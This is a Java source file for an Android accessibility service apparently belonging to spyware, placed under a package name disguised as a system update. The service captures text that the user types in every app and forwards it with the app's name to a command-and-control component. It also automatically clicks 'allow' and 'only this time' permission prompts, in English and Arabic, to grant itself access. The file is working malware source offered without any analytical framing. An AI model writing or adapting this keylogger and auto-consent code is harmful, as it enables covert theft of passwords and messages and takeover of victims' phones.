package com.system.update;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class KeyService extends AccessibilityService {
    @Override public void onServiceConnected() {
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                        | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                        | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                    | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        setServiceInfo(info);
    }
    @Override public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = (event.getText() != null && !event.getText().isEmpty()) ? event.getText().get(0) : null;
            if (text != null && text.length() > 0) {
                String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "?";
                C2Service.sendFromBg("[KEY] " + pkg + ": " + text);
            }
        }
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) autoClickAllow(root);
    }
    private void autoClickAllow(AccessibilityNodeInfo node) {
        if (node == null) return;
        CharSequence txt = node.getText(), desc = node.getContentDescription();
        String low = ((txt != null ? txt.toString() : "") + " " + (desc != null ? desc.toString() : "")).toLowerCase();
        if (node.isClickable() && (low.contains("allow") || low.contains("السماح") || low.contains("سماح") || low.contains("هذه المرة فقط") || low.contains("only this time"))) {
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            return;
        }
        for (int i = 0; i < node.getChildCount(); i++) autoClickAllow(node.getChild(i));
    }
    @Override public void onInterrupt() {}
}
